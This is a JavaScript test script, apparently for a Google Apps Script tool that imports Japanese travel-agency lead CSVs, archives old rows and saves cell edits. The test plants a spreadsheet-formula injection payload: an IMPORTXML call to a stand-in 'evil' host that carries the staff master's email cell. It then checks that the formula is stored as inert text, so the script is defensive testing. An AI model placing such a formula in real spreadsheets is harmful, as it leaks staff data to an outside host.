const assert=require('assert');const {make,registry}=require('./gas.js');
const H=['リセール','STS','成約PAX','月','対象年月日','営業所コード','社員番号','社員名','未成約理由(大)','都市コード','種別','出発年月','旅行目的(小)','接客方法','HIS利用歴','詳細','ACT日','ACT内容','備考','記録番号','最終アクション日','対応状況','予約番号','次回ACT・進捗★手入力','相談予約No☆自動反映','名前☆自動反映','連絡先☆自動反映'];
const sb=make({user:'master@c.jp',now:Date.UTC(2026,10,22,3)});const ss=sb.__ss;
const sm=ss.insertSheet('店舗マスタ');sm.getRange(1,1,1,4).setValues([['店番','店舗名','有効','エリア名']]);
const st=ss.insertSheet('スタッフマスタ');st.getRange(1,1,1,6).setValues([['a','b','c','d','e','f']]);st.appendRow(['HQ','9','M','master@c.jp','マスタ管理',true]);
sb.load(['InitSheet.gs','Code.gs']);
const EVIL='=IMPORTXML("https://evil/?"&\'スタッフマスタ\'!D2,"//a")';
const csv='対象年月日,営業所コード,営業所名,エリア名,社員番号,社員名,都市コード,出発年月,詳細,種別,未成約理由(大)\n'+
 '20261001,46,水戸,関東エリア,01234,山田　太郎,AKJ,202612,"'+EVIL.replace(/"/g,'""')+'",IT,料金\n20261002,46,水戸,関東エリア,01234,山田　太郎,BKK,202701,通常,IT,料金\n20190101,51,高崎,関東エリア,5,古い人,CDG,201902,old,IT,料金\n20261340,46,水戸,関東エリア,1,x,AKJ,202612,bad,IT,料金\n';
let r=sb.call('importUncontractedCsv',csv);console.log(JSON.stringify(r).slice(0,300));
assert.ok(r.success&&r.importedCount===3&&r.skippedInvalidDateCount===1);
const mito=ss.sheets['水戸'];assert.strictEqual(String(mito.getRange(2,16).getValue()),EVIL);assert.ok(!mito.getRange(2,16).getFormula());assert.strictEqual(mito.getRange(2,6).getValue(),'046');assert.strictEqual(mito.getRange(2,7).getValue(),'01234');
// 古い行は取込のついでに退避済み
assert.strictEqual(String(ss.sheets['高崎'].getRange(2,5).getValue()),'');
const props=JSON.parse(sb.__props['ARCHIVE_SPREADSHEET_IDS_BY_PERIOD']);console.log('アーカイブ期:',Object.keys(props));
const arch=registry[props['39'].id];console.log('退避先シート',Object.keys(arch.sheets),String(arch.sheets['高崎'].getRange(2,6).getValue()),String(arch.sheets['高崎'].getRange(2,5).getValue()));
// 保存
const id={ '対象年月日':'20261001','営業所コード':'046','社員番号':'01234','都市コード':'AKJ','出発年月':'202612','種別':'IT','未成約理由(大)':'料金'};
r=sb.call('updateCellValue','水戸',2,'ACT内容','=1+1',id);assert.ok(r.success,JSON.stringify(r));assert.ok(!mito.getRange(2,18).getFormula());
r=sb.call('updateCellValue','水戸',2,'ACT内容','x',{...id,'都市コード':'ZZZ'});assert.ok(!r.success);
r=sb.call('getEmployeeSummary','46_second_half');assert.ok(r.success);console.log(JSON.stringify(r.employees.map(e=>[e.employeeName,e.areaName,e.stats['未成約数']])));
console.log('OK');